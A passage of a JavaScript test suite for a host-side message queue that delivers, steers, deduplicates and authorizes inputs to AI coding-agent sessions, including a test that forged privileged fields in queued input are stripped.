  let armed = false, releaseWrite;
  const gate = new Promise(resolve => { releaseWrite = resolve; });
  const h = createHarness({ persistQueueSnapshot: async () => { if (armed) await gate; } });
  await enqueue(h, 'auth-fence', { clientId: 'a', text: 'first' });
  await enqueue(h, 'auth-fence', { clientId: 'b', text: 'second' });
  await waitFor(() => h.maker.sessions.get('auth-fence')?.sent.length === 1);
  let revoked = false, gateCalls = 0;
  const assertAuthorized = async () => {
    gateCalls += 1;
    if (revoked) throw new Error('PLUGIN_REVOKED');
  };
  armed = true;
  const writing = h.queue.updateText('auth-fence', 'b', 'edited');
  const holding = h.queue.setHold('auth-fence', 'b', { assertAuthorized });
  revoked = true;
  armed = false;
  releaseWrite();
  await writing;
  await assert.rejects(holding, /PLUGIN_REVOKED/);
  assert.equal(gateCalls, 2);
  const row = h.queue.projection('auth-fence').pendingQueue.find(item => item.clientId === 'b');
  assert.equal(row?.held, undefined);
  const session = h.maker.getSession('auth-fence');
  session.emit({ type: 'done' });
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'edited']);
  await h.queue.dispose();
});

test('restored edited report waits for the Host persistence fence before sending', async t => {
  let armed = false, releaseWrite, enteredWrite, finish;
  const writing = new Promise(resolve => { enteredWrite = resolve; });
  const gate = new Promise(resolve => { releaseWrite = resolve; });
  const outcome = new Promise(resolve => { finish = resolve; });
  const h = createHarness({
    loadQueueSnapshot: async () => [{ clientId: 'edited-report', text: 'edited report',
      durableDelivery: true, orcaReportDeliveryFence: true,
      chatMessage: { clientId: 'edited-report', role: 'user', content: 'edited report' },
      createOpts: { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp' } }],
    persistQueueSnapshot: async () => { if (armed) { enteredWrite(); await gate; } },
    hub: { publish: event => { if (event.projection?.error) finish('error:' + event.projection.error); } },
  });
  const create = h.maker.createSession;
  h.maker.createSession = async options => {
    const session = await create(options);
    const send = session.send;
    session.send = async (...args) => { const result = await send(...args); finish('sent'); return result; };
    return session;
  };
  t.after(async () => { releaseWrite(); await h.queue.dispose(); });
  {
    const restored = await h.queue.getProjection('edited-report-task');
    assert.equal(restored.queuePaused, true);
    assert.equal(restored.pendingQueue[0].orcaReportDeliveryFence, undefined);
    assert.equal(h.maker.sessions.size, 0);
    armed = true;
    const editing = h.queue.updateText('edited-report-task', 'edited-report', 'owner edited report');
    const resuming = h.queue.resume('edited-report-task');
    await writing;
    assert.equal(h.maker.sessions.size, 0);
    releaseWrite();
    await editing;
    await resuming;
    assert.equal(await outcome, 'sent');
    assert.deepEqual(h.maker.getSession('edited-report-task').sent, ['owner edited report']);
  }
});

test('a model startup failure keeps the accepted queue head for explicit retry', async () => {
  const h = createHarness();
  const create = h.maker.createSession;
  h.maker.createSession = async () => { throw new Error('binary unavailable'); };
  await h.queue.enqueue('s', { clientId: 'retry-head', text: 'keep this input' });
  await waitFor(() => Boolean(h.queue.projection('s').error));
  assert.equal(h.queue.projection('s').pendingQueue[0].clientId, 'retry-head');
  assert.equal(h.persisted.length, 0);
  h.maker.createSession = create;
  await h.queue.retryLastError('s');
  await waitFor(() => h.maker.getSession('s')?.sent.length === 1);
  assert.deepEqual(h.maker.getSession('s').sent, ['keep this input']);
  await h.queue.dispose();
});

test('retry and clear-error act only on the tail recovery they name', async () => {
  const h = createHarness();
  const create = h.maker.createSession;
  h.maker.createSession = async () => { throw new Error('binary unavailable'); };
  await h.queue.enqueue('s', { clientId: 'retry-head', text: 'keep this input' });
  await waitFor(() => Boolean(h.queue.projection('s').error));
  const tail = h.queue.projection('s').tailRecovery;
  assert.equal(tail.action, 'retry');
  assert.equal(tail.targetClientId, 'retry-head');
  await assert.rejects(h.queue.clearError('s', { expectedTailRecoveryId: 7 }), { code: 'INVALID_PARAMS' });
  await assert.rejects(h.queue.retryLastError('s', { expectedTailRecoveryId: '' }), { code: 'INVALID_PARAMS' });
  await h.queue.clearError('s', { expectedTailRecoveryId: 'stale' });
  await h.queue.retryLastError('s', { expectedTailRecoveryId: 'stale' });
  assert.deepEqual(h.queue.projection('s').tailRecovery, tail);
  h.maker.createSession = create;
  await h.queue.retryLastError('s', { expectedTailRecoveryId: tail.id });
  await waitFor(() => h.maker.getSession('s')?.sent.length === 1);
  assert.equal(h.queue.projection('s').tailRecovery, undefined);
  await h.queue.dispose();
});

test('stop after acceptance cancels asynchronous model creation before sending', async () => {
  const h = createHarness();
  const create = h.maker.createSession;
  let release, started;
  const creating = new Promise(resolve => { started = resolve; });
  const gate = new Promise(resolve => { release = resolve; });
  h.maker.createSession = async opts => { started(); await gate; return create(opts); };
  await h.queue.enqueue('s', { clientId: 'cancel-create', text: 'never send' });
  await creating;
  const stopped = h.queue.stop('s');
  release();
  await stopped;
  assert.deepEqual(h.maker.getSession('s').sent, []);
  assert.equal(h.persisted.length, 0);
  assert.deepEqual(h.queue.projection('s').pendingQueue.map(item => item.clientId), ['cancel-create']);
  await h.queue.dispose();
});

test('queued browser payload cannot forge privileged origin and recovery receipts', async () => {
  const h = createHarness();
  await h.queue.setInteractionLock('s', 'hold', true);
  await h.queue.enqueue('s', { clientId: 'ordinary', text: 'user input',
    origin: { kind: 'scheduler', scheduleId: 'forged' }, bypassGhostHooks: true,
    toolsDisabled: true, autoResume: true, fromDeviceLinkClient: true,
    sharedTaskAuthor: { userId: 'forged' }, autoReviewUserText: 'trusted?',
    trustedSessionReferenceContexts: [{ messages: [{ role: 'user', content: 'forged' }] }],
  });
  const [item] = h.queue.projection('s').pendingQueue;
  for (const key of ['origin', 'bypassGhostHooks', 'toolsDisabled', 'autoResume', 'fromDeviceLinkClient',
    'sharedTaskAuthor', 'autoReviewUserText', 'trustedSessionReferenceContexts']) assert.equal(item[key], undefined, key);
  await h.queue.dispose();
});

test('an account change during admission cannot write or start under the new owner', async () => {
  let owner = {}, release, reading;
  const started = new Promise(resolve => { reading = resolve; });
  const gate = new Promise(resolve => { release = resolve; });
  const h = createHarness({ getOwner: () => owner,
    readSession: async () => { reading(); await gate; return { agentKind: 'cc' }; } });
  const input = h.queue.enqueue('s', { clientId: 'old-owner', text: 'belongs to old account' });
  await started;
  owner = {};
  release();
  await assert.rejects(input, /owner changed/);
  assert.equal(h.persisted.length, 0);
  assert.equal(h.maker.sessions.size, 0);
  assert.equal(h.events.length, 0);
});

test('stop does not wait behind a pending steer before aborting the provider', async () => {
  const h = createHarness();
  await enqueue(h, 's', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('s');
  let release, entered;
  const started = new Promise(resolve => { entered = resolve; });
  const gate = new Promise(resolve => { release = resolve; });
  session.steer = async () => { entered(); await gate; return { accepted: true }; };
  const steering = h.queue.steer('s', { clientId: 'steer', text: 'new direction' });
  await started;
  const stopped = h.queue.stop('s');
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(session.aborted, 1);
  } finally {
    release();
    await Promise.allSettled([steering, stopped]);
    await h.queue.dispose();
  }
});

test('a steer sends the authored text as its auto-review source', async () => {
  const h = createHarness();
  await enqueue(h, 'steer-auth', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-auth');
  let seen;
  session.steer = async (_text, options) => { seen = options; return { accepted: true }; };
  await h.queue.steer('steer-auth', { clientId: 'steer-auth-1', text: 'go on' });
  await waitFor(() => seen !== undefined);
  assert.equal(seen[AUTO_REVIEW_SOURCE_CONTENT], 'go on');
  await h.queue.dispose();
});

test('steering a queued row takes it out of the queue, as the desktop does', async () => {
  const h = createHarness();
  await enqueue(h, 'steer-row', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-row');
  const steered = [];
  session.steer = async (text, options) => { steered.push({ text, options }); return { accepted: true }; };
  await h.queue.enqueue('steer-row', { clientId: 'queued', text: 'queued follow-up' });
  assert.deepEqual(h.queue.projection('steer-row').pendingQueue.map(item => item.clientId), ['queued']);

  assert.equal(await h.queue.steer('steer-row', { clientId: 'queued', text: 'queued follow-up' }, undefined,
    { removeFromQueue: true, touchUserSend: true }), true);
  await waitFor(() => steered.length === 1);
  assert.equal(steered[0].text.content, 'queued follow-up');
  assert.equal(steered[0].options[AUTO_REVIEW_DELEGATED_CONTINUATION], undefined);
  assert.equal(steered[0].options[AUTO_REVIEW_SOURCE_CONTENT], 'queued follow-up');
  assert.deepEqual(h.queue.projection('steer-row').pendingQueue, []);
  await h.queue.dispose();
});

test('ordinary queued input settles a lost Host terminal without a steer or another wake', async t => {
  const h = createHarness();
  const id = 'queued-before-host-idle';
  t.after(async () => { t.mock.timers.reset(); await h.queue.dispose(); });
  await enqueue(h, id, { clientId: 'first', text: 'first' });
  const session = h.maker.getSession(id);
  const generation = session.getTurnGeneration();
  t.mock.timers.enable({ apis: ['Date', 'setTimeout'], now: Date.now() });
  await h.queue.enqueue(id, { clientId: 'second', text: 'second' });
  await settle();
  t.mock.timers.tick(2_000);
  await settle();
  assert.deepEqual(session.sent, ['first']);
  session.getObservedCurrentTurnTerminal = () => session.getTurnGeneration() === generation
    ? { kind: 'done', generation } : { kind: 'none' };
  session.running = false;
  for (let i = 0; i < 20; i++) { t.mock.timers.tick(250); await settle(); }
  await settleUntil(() => session.sent.length >= 2, 'the queued input reached the engine');
  assert.deepEqual(session.sent, ['first', 'second']);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
  assert.equal(session.aborted, 0);
  assert.deepEqual(session.steerMessages, []);
});

test('FB-1022 queued steer settles a lost Host terminal before dispatching FIFO', async t => {
  const ended = Promise.withResolvers();
  const release = Promise.withResolvers();
  let markedEnded = 0;
  const h = createHarness({ markEnded: async () => {
    if (++markedEnded === 1) { ended.resolve(); await release.promise; }
  } });
  t.after(async () => { release.resolve(); await h.queue.dispose(); });
  const id = 'lost-host-terminal';
  await enqueue(h, id, { clientId: 'first', text: 'first' });
  const session = h.maker.getSession(id);
  await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
  await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
  const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
    hasSendToSessionLock: id => sendToSessionLocks.get(id) ?? false, getCoordinator: h.queue.orcaCoordinator });
  const generation = session.getTurnGeneration();
  session.getObservedCurrentTurnTerminal = () => session.getTurnGeneration() === generation
    ? { kind: 'done', generation } : { kind: 'none' };
  session.running = false;
  assert.equal(h.queue.isTurnRunning(id), true);
  assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
  await waitFor(() => markedEnded === 1);
  await ended.promise;
  assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
  assert.deepEqual(session.sent, ['first']);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
  release.resolve();
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'head']);
  session.emit({ type: 'done', source: 'claude-code', data: {}, sessionInstanceId: session.instanceId,
    sessionTurnGeneration: generation });
  session.running = true;
  assert.equal(h.queue.isTurnRunning(id), true);
  assert.deepEqual(session.sent, ['first', 'head']);
  session.emit({ type: 'done', source: 'claude-code', data: {}, sessionInstanceId: session.instanceId,
    sessionTurnGeneration: session.getTurnGeneration() });
  await waitFor(() => session.sent.length === 3);
  assert.deepEqual(session.sent, ['first', 'head', 'tail']);
  assert.equal(session.aborted, 0);
  assert.equal(session.steerMessages.length, 0);
  session.emit({ type: 'done', source: 'claude-code', data: {}, sessionInstanceId: session.instanceId,
    sessionTurnGeneration: session.getTurnGeneration() });
  await waitFor(() => !h.queue.isTurnRunning(id));
  assert.equal(markedEnded, 3);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
});

test('FB-1022 Host resumes a queued steer after the send lock releases', async t => {
  const h = createHarness();
  t.after(async () => { await h.queue.dispose(); });
  const id = 'lost-host-terminal-send-lock';
  await enqueue(h, id, { clientId: 'first', text: 'first' });
  const session = h.maker.getSession(id);
  await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
  await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
  const generation = session.getTurnGeneration();
  session.getObservedCurrentTurnTerminal = () => ({ kind: 'done', generation });
  session.running = false;
  const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
    hasSendToSessionLock: id => sendToSessionLocks.get(id) ?? false, getCoordinator: h.queue.orcaCoordinator });
  const release = await acquireSendToSessionLock(id);
  try {
    for (let attempt = 0; attempt < 2; attempt++) {
      assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
    }
    assert.deepEqual(session.sent, ['first']);
  } finally {
    release();
  }
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'head']);
  session.emit({ type: 'done', source: 'claude-code', data: {}, sessionInstanceId: session.instanceId,
    sessionTurnGeneration: session.getTurnGeneration() });
  await waitFor(() => session.sent.length === 3);
  assert.deepEqual(session.sent, ['first', 'head', 'tail']);
});

for (const mode of ['history', 'provider', 'locked', 'repeated', 'new-turn', 'replaced', 'stopped', 'denied', 'accepted', 'failed-turn']) {
  test(`a queued Host steer settles after its turn ended: ${mode}`, async t => {
    const entered = Promise.withResolvers();
    const release = Promise.withResolvers();
    const lock = Promise.withResolvers();
    let gated = false;
    const h = createHarness({ readAuthorizationHistory: async () => {
      if (gated && mode === 'history') { entered.resolve(); await release.promise; }
      return [];
    } });
    t.after(async () => { t.mock.timers.reset(); release.resolve(); lock.resolve(); await h.queue.dispose(); });
    const id = `ended-host-steer-${mode}`;
    await enqueue(h, id, { clientId: 'first', text: 'first' });
    const session = h.maker.getSession(id);
    t.mock.timers.enable({ apis: ['Date', 'setTimeout'], now: Date.now() });
    let headSignals = 0;
    t.after(h.maker.onSent(key => { if (key === id && session.sent.at(-1) === 'head') headSignals++; }));
    const elapse = async () => {
      for (let i = 0; i < 20; i++) { await settle(); t.mock.timers.tick(250); }
      await settle();
    };
    await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
    await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
    const coordinator = h.queue.orcaCoordinator();
    const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
      hasSendToSessionLock: key => sendToSessionLocks.get(key) ?? false, getCoordinator: h.queue.orcaCoordinator });
    const finish = async (type = 'done') => {
      session.running = false;
      session.emit({ type, source: 'claude-code', data: type === 'error' ? { message: 'synthetic failure' } : {},
        sessionInstanceId: session.instanceId, sessionTurnGeneration: session.getTurnGeneration() });
      await settle();
    };
    let steerCalls = 0;
    session.steer = async () => {
      steerCalls++;
      if (mode !== 'history') { entered.resolve(); await release.promise; }
      if (mode === 'accepted') return { accepted: true };
      throw new Error('Session has no active turn to steer');
    };
    gated = true;
    const steering = mode === 'denied'
      ? coordinator.steerControlInput(id, { queuedClientId: 'tail' }, { session, turnGeneration: session.getTurnGeneration(),
        beforeMutation: async () => { entered.resolve(); await release.promise; throw new Error('authority revoked'); } })
      : adapter.steerStoredControlMessage(id, 'tail');
    const denied = mode === 'denied' ? assert.rejects(steering, /authority revoked/) : null;
    await entered.promise;
    if (mode !== 'accepted') await finish(mode === 'failed-turn' ? 'error' : 'done');
    assert.deepEqual(session.sent.filter(text => !text.startsWith('steer:')), ['first']);
    if (mode === 'new-turn') { session.generation++; session.running = true; }
    if (mode === 'replaced') await h.maker.createSession(session.options);
    if (mode === 'stopped') await h.queue.stop(id, { keepQueue: true, pauseQueue: true });
    const held = mode === 'locked' ? withSendToSessionLock(id, () => lock.promise) : null;
    if (mode === 'repeated') await adapter.steerStoredControlMessage(id, 'tail');
    release.resolve();
    if (denied) await denied;
    else if (mode === 'accepted') assert.deepEqual(await steering, { kind: 'steered' });
    else assert.equal((await steering).kind, 'queued');
    if (mode === 'repeated') await adapter.steerStoredControlMessage(id, 'tail');
    if (mode === 'accepted') await finish();
    if (['locked', 'new-turn', 'replaced', 'stopped', 'failed-turn'].includes(mode)) {
      await elapse();
      assert.deepEqual(session.sent, ['first']);
      assert.deepEqual(h.maker.getSession(id).sent, mode === 'replaced' ? [] : ['first']);
      if (mode === 'locked') { lock.resolve(); await held; }
      if (mode === 'new-turn') await finish();
      if (['replaced', 'stopped', 'failed-turn'].includes(mode)) {
        assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
        return;
      }
    }
    await elapse();
    await settleUntil(() => headSignals >= 1, 'the queued head input reached the engine');
    assert.equal(headSignals, 1);
    await elapse();
    assert.equal(headSignals, 1);
    assert.deepEqual(session.sent.filter(text => !text.startsWith('steer:')), ['first', 'head']);
    assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), mode === 'accepted' ? [] : ['tail']);
    assert.equal(steerCalls, mode === 'denied' ? 0 : 1);
  });
}

for (const boundary of ['resumed', 'unknown-terminal', 'error-terminal', 'old-generation', 'closing', 'replaced']) {
  test(`FB-1022 Host leaves queued work intact at the ${boundary} boundary`, async t => {
    let ended = 0;
    const h = createHarness({ markEnded: async () => { ended++; } });
    t.after(async () => { t.mock.timers.reset(); await h.queue.dispose(); });
    const id = `lost-host-terminal-${boundary}`;
    await enqueue(h, id, { clientId: 'first', text: 'first' });
    const session = h.maker.getSession(id);
    await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
    await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
    const generation = session.getTurnGeneration();
    session.getObservedCurrentTurnTerminal = () => boundary === 'unknown-terminal' ? { kind: 'none' }
      : boundary === 'error-terminal' ? { kind: 'error', generation, message: 'original error' }
      : { kind: 'done', generation: boundary === 'old-generation' ? generation - 1 : generation };
    session.running = false;
    const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
      hasSendToSessionLock: id => sendToSessionLocks.get(id) ?? false, getCoordinator: h.queue.orcaCoordinator });
    t.mock.timers.enable({ apis: ['Date', 'setTimeout'], now: Date.now() });
    assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
    if (boundary === 'resumed') session.running = true;
    if (boundary === 'closing') session.closing = true;
    if (boundary === 'replaced') {
      const replacement = await h.maker.createSession(session.options);
      replacement.generation = generation;
      replacement.getObservedCurrentTurnTerminal = () => ({ kind: 'done', generation });
    }
    for (let i = 0; i < 8; i++) { await settle(); t.mock.timers.tick(250); }
    await settle();
    assert.equal(ended, 0);
    assert.equal(h.queue.isTurnRunning(id), true);
    assert.deepEqual(session.sent, ['first']);
    assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
    assert.equal(session.aborted, 0);
    assert.equal(session.steerMessages.length, 0);
    if (boundary === 'replaced') h.maker.sessions.set(id, session);
    session.closing = false;
  });
}

test('FB-1022 Host respects an execution pause and head edit lock after idle reconciliation', async t => {
  const h = createHarness();
  t.after(async () => { t.mock.timers.reset(); await h.queue.dispose(); });
  const id = 'lost-host-terminal-gates';
  await enqueue(h, id, { clientId: 'first', text: 'first' });
  const session = h.maker.getSession(id);
  await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
  await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  await h.queue.setEditLock(id, 'head', true);
  const generation = session.getTurnGeneration();
  session.getObservedCurrentTurnTerminal = () => ({ kind: 'done', generation });
  session.running = false;
  const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
    hasSendToSessionLock: id => sendToSessionLocks.get(id) ?? false, getCoordinator: h.queue.orcaCoordinator });
  t.mock.timers.enable({ apis: ['Date', 'setTimeout'], now: Date.now() });
  assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
  for (let i = 0; i < 8; i++) { await settle(); t.mock.timers.tick(250); }
  assert.deepEqual(session.sent, ['first']);
  coordinator.setExecutionPaused(id, false);
  for (let i = 0; i < 8; i++) { await settle(); t.mock.timers.tick(250); }
  assert.deepEqual(session.sent, ['first']);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
  await h.queue.setEditLock(id, 'head', false);
  for (let i = 0; i < 8 && session.sent.length < 2; i++) { await settle(); t.mock.timers.tick(250); }
  await settleUntil(() => session.sent.length === 2, 'edited head reached the engine');
  assert.deepEqual(session.sent, ['first', 'head']);
  assert.equal(session.aborted, 0);
  assert.equal(session.steerMessages.length, 0);
});

test('a queued-row steer that loses a race with Stop does not steer the stopped task', async () => {
  let gate = null;
  let entered = null;
  const h = createHarness({ readSession: async id => {
    if (gate) { entered.resolve(); await gate; }
    return { id, status: 'active', agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp',
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false };
  } });
  await enqueue(h, 'steer-race', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-race');
  let steers = 0;
  session.steer = async () => { steers += 1; return { accepted: true }; };
  await h.queue.enqueue('steer-race', { clientId: 'queued', text: 'queued follow-up' });
  const release = Promise.withResolvers();
  entered = Promise.withResolvers();
  gate = release.promise;
  const steering = h.queue.steer('steer-race', { clientId: 'queued', text: 'queued follow-up' }, undefined,
    { removeFromQueue: true });
  await entered.promise;
  gate = null;
  const stopping = h.queue.stop('steer-race');
  release.resolve();
  const [steered, stopped] = await Promise.allSettled([steering, stopping]);
  assert.equal(steered.status, 'rejected');
  assert.equal(stopped.status, 'fulfilled');
  assert.equal(steers, 0);
  assert.deepEqual(h.queue.projection('steer-race').pendingQueue.map(item => item.clientId), ['queued']);
  await h.queue.dispose();
});

test('a queued-row steer for a row another controller withdrew delivers nothing', async () => {
  const h = createHarness();
  await enqueue(h, 'steer-withdrawn', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-withdrawn');
  let steers = 0;
  session.steer = async () => { steers += 1; return { accepted: true }; };
  await h.queue.enqueue('steer-withdrawn', { clientId: 'queued', text: 'queued follow-up' });
  await h.queue.enqueue('steer-withdrawn', { clientId: 'later', text: 'later follow-up' });
  await h.queue.remove('steer-withdrawn', 'queued');

  assert.equal(await h.queue.steer('steer-withdrawn', { clientId: 'queued', text: 'queued follow-up' }, undefined,
    { removeFromQueue: true }), false);
  assert.equal(steers, 0);
  assert.deepEqual(h.queue.projection('steer-withdrawn').pendingQueue.map(item => item.clientId), ['later']);
  assert.equal(h.persisted.some(row => row.clientId === 'queued'), false);
  await h.queue.dispose();
});

test('a queued-row steer retried after its row was delivered reports the delivered steer', async () => {
  const h = createHarness({ getPersistedClientIds: async (_id, ids) => new Set(ids.filter(clientId => clientId === 'delivered')) });
  await enqueue(h, 'steer-retried', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-retried');
  let steers = 0;
  session.steer = async () => { steers += 1; return { accepted: true }; };

  assert.equal(await h.queue.steer('steer-retried', { clientId: 'delivered', text: 'delivered follow-up' }, undefined,
    { removeFromQueue: true }), true);
  assert.equal(await h.queue.steer('steer-retried', { clientId: 'unknown', text: 'unknown follow-up' }, undefined,
    { removeFromQueue: true }), false);
  assert.equal(steers, 0);
  assert.deepEqual(h.queue.projection('steer-retried').pendingQueue, []);
  await h.queue.dispose();
});

function steerDedupeHost(t, id) {
  t = lifoCleanup(t);
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-steer-dedupe-'));
  const delivered = [];
  let sqlite;
  const close = () => { clearCurrentDbClient(); sqlite?.close(); };
  t.after(() => { close(); rmSync(root, { recursive: true, force: true }); });
  const start = async runningId => {
    close();
    sqlite = new Database(path.join(root, 'queue.sqlite'));
    sqlite.exec(`CREATE TABLE IF NOT EXISTS messages(client_id TEXT, session_id TEXT,
      PRIMARY KEY(session_id, client_id));
      CREATE TABLE IF NOT EXISTS sessions(id TEXT PRIMARY KEY, active_turn_started_at INTEGER, last_turn_ended_at INTEGER,
      provider_id TEXT)`);
    sqlite.prepare('INSERT OR IGNORE INTO sessions(id) VALUES (?)').run(id);
    setCurrentDbClient({ drizzle: drizzle(sqlite) }, 'isolated-test');
    const h = createHarness({
      getPersistedClientIds: getPersistedInputClientIds,
      persistMessage: async (sessionId, row) => {
        if (row.role !== 'user') return;
        sqlite.prepare('INSERT OR IGNORE INTO messages(session_id,client_id) VALUES (?,?)').run(sessionId, row.clientId);
      },
    });
    t.after(() => h.queue.dispose());
    await enqueue(h, id, { clientId: runningId, text: 'long job' });
    h.maker.getSession(id).steer = async message => { delivered.push(message.content); return { accepted: true }; };
    return { steer: text => h.queue.steer(id, { clientId: text, text }, undefined, { touchUserSend: true }),
      dispose: () => h.queue.dispose() };
  };
  return { delivered, start };
}

test('a steer sent again by another window is delivered once, however many steers came between', { timeout: 30_000 }, async t => {
  const { delivered, start } = steerDedupeHost(t, 'steer-two-windows');
  const host = await start('running');
  assert.deepEqual(await Promise.all([host.steer('guide'), host.steer('guide')]), [true, true]);
  assert.deepEqual(delivered, ['guide']);
  const later = Array.from({ length: 33 }, (_, index) => `later-${index}`);
  for (const text of later) assert.equal(await host.steer(text), true);
  assert.equal(await host.steer('guide'), true);
  assert.deepEqual(delivered, ['guide', ...later]);
});

test('a delivered steer sent again after the Host restarts is not delivered twice, and a new one still is', { timeout: 30_000 }, async t => {
  const { delivered, start } = steerDedupeHost(t, 'steer-restart');
  const first = await start('running-before');
  assert.equal(await first.steer('guide'), true);
  await first.dispose();
  const restarted = await start('running-after');
  assert.equal(await restarted.steer('guide'), true);
  assert.deepEqual(delivered, ['guide']);
  assert.equal(await restarted.steer('unsent guide'), true);
  assert.deepEqual(delivered, ['guide', 'unsent guide']);
});

async function steerLookupHost(t, id, overrides) {
  const lookup = { calls: 0, read: async () => new Set() };
  const h = createHarness({ ...overrides,
    getPersistedClientIds: async (_id, clientIds) => { lookup.calls++; return lookup.read(clientIds); } });
  t.after(() => h.queue.dispose());
  await enqueue(h, id, { clientId: 'running', text: 'long job' });
  const delivered = [];
  h.maker.getSession(id).steer = async message => { delivered.push(message.content); return { accepted: true }; };
  lookup.calls = 0;
  return { h, lookup, delivered, steer: (item, control) => h.queue.steer(id, item, control) };
}
const unreadableRecord = async () => { throw new Error('SQLITE_BUSY: select client_id from messages'); };

test('a steer whose delivery record cannot be read is refused without database details, and is delivered once after', async t => {
  const { lookup, delivered, steer } = await steerLookupHost(t, 'steer-unreadable');
  lookup.read = unreadableRecord;
  await assert.rejects(steer({ clientId: 'guide', text: 'guide' }), error => {
    assert.equal(error.code, 'INTERNAL');
    assert.equal(error.message, '[INTERNAL] REMOTE_OPTIMISTIC_SESSION_STATE_UNAVAILABLE: input dedupe state unavailable');
    assert.equal(error.cause, undefined);
    return true;
  });
  assert.deepEqual(delivered, []);
  lookup.read = async () => new Set();
  assert.equal(await steer({ clientId: 'guide', text: 'guide' }), true);
  assert.equal(await steer({ clientId: 'guide', text: 'guide' }), true);
  assert.deepEqual(delivered, ['guide']);
});

test('a steer this Host still remembers is answered while the delivery record cannot be read', async t => {
  const { lookup, delivered, steer } = await steerLookupHost(t, 'steer-remembered');
  assert.equal(await steer({ clientId: 'guide', text: 'guide' }), true);
  lookup.calls = 0;
  lookup.read = unreadableRecord;
  assert.equal(await steer({ clientId: 'guide', text: 'guide' }), true);
  assert.equal(lookup.calls, 0);
  assert.deepEqual(delivered, ['guide']);
});

test('a repeated steer whose first delivery is uncertain is neither confirmed nor sent again', async t => {
  const id = 'steer-uncertain';
  const row = { clientId: 'parked', text: 'parked', persistedContent: 'parked', hostAcceptedAtMs: Date.now(), deliveryUncertain: true,
    chatMessage: { clientId: 'parked', role: 'user', content: 'parked' }, createOpts: startupRow };
  const { h, lookup, delivered, steer } = await steerLookupHost(t, id, { loadQueueSnapshot: async () => [structuredClone(row)] });
  assert.equal(h.queue.projection(id).pendingQueue.find(item => item.clientId === 'parked')?.deliveryUncertain, true);
  for (const saved of [[], ['parked']]) {
    lookup.read = async () => new Set(saved);
    assert.equal(await steer({ clientId: 'parked', text: 'parked' }), false);
  }
  assert.deepEqual(delivered, []);
});

test('a steer without a usable clientId is refused before the delivery record is read', async t => {
  const { lookup, delivered, steer } = await steerLookupHost(t, 'steer-no-client-id');
  for (const clientId of [undefined, null, 7, '', '  ']) {
    await assert.rejects(steer({ clientId, text: 'guide' }), { code: 'INVALID_PARAMS' });
  }
  assert.equal(lookup.calls, 0);
  assert.deepEqual(delivered, []);
});

test('a repeated steer is not confirmed once its authority is lost', async t => {
  const id = 'steer-authority-lost';
  const { h, lookup, delivered, steer } = await steerLookupHost(t, id);
  const expired = { beforeMutation: async () => { throw new Error('authority revoked'); } };
  const guest = sharedTaskMember(id, 'guest');
  lookup.read = async () => new Set(['saved']);
  await assert.rejects(steer({ clientId: 'saved', text: 'saved' }, expired), /authority revoked/);
  await assert.rejects(steer({ clientId: 'running', text: 'long job' }, expired), /authority revoked/);
  lookup.read = async () => { guest.access.revoked = true; return new Set(['saved']); };
  await assert.rejects(guest.as('maker:input:steer', () =>
    h.queue.steer(id, { clientId: 'saved', text: 'saved' })), /PERMISSION_DENIED/);
  assert.deepEqual(delivered, []);
});

test('remote queue edit unlocks are scoped to the device and edit attempt', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  const id = 'edit-recovery';
  await enqueue(h, id, { clientId: 'running', text: 'running' });
  await h.queue.enqueue(id, { clientId: 'queued', text: 'queued' });
  const lock = (device, editLockId, locked) => runDeviceLinkInvokeContext({
    controllerDeviceId: device, controllerPlatform: 'ios', channel: 'maker:input:set-edit-lock',
  }, () => h.queue.setEditLock(id, 'queued', locked, { editLockId }));
  assert.equal((await lock('a', 'one', true)).editLockId, 'one');
